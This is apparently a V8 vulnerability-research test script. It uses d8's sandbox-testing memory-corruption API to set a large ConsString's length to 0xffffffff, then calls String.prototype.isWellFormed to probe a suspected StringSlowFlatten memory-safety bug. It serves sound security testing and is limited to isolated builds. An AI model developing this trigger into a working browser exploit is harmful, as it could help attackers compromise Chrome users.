// Diagnostic for the V8 15.8 Torque StringSlowFlatten candidate.
// This is intentionally corrupting test data; run only in isolated d8 with
// --sandbox-testing. Do not run on a production Chrome process.
// Flags: --sandbox-testing --allow-natives-syntax

if (typeof Sandbox !== 'object' ||
    typeof Sandbox.corruptObjectField !== 'function') {
  throw new Error('d8 must be built with v8_enable_memory_corruption_api=true');
}

// Build a two-byte ConsString DAG, keeping intermediate cached lengths small
// enough that concatenation itself remains ordinary. The official V8 sandbox
// regression for ToCString uses the same shape-building pattern.
let s = '\u0800'.repeat(16);
for (let i = 0; i < 27; ++i) {
  s = s + s;
  Sandbox.corruptObjectField(s, 'length', 32);
}

// Signed int32 -1 bit pattern. Candidate path: StringSlowFlatten converts it
// to uint32 for allocation but passes the signed field to the C++ writer.
Sandbox.corruptObjectField(s, 'length', 0xffffffff);
print('corrupted root length; calling String.prototype.isWellFormed');

// The two-byte slow path calls Flatten(s). A successful return without an
// ASan / sandbox diagnostic falsifies this specific trigger shape.
const result = String.prototype.isWellFormed.call(s);
print('returned:', result, 'length:', s.length);
throw new Error('candidate returned normally');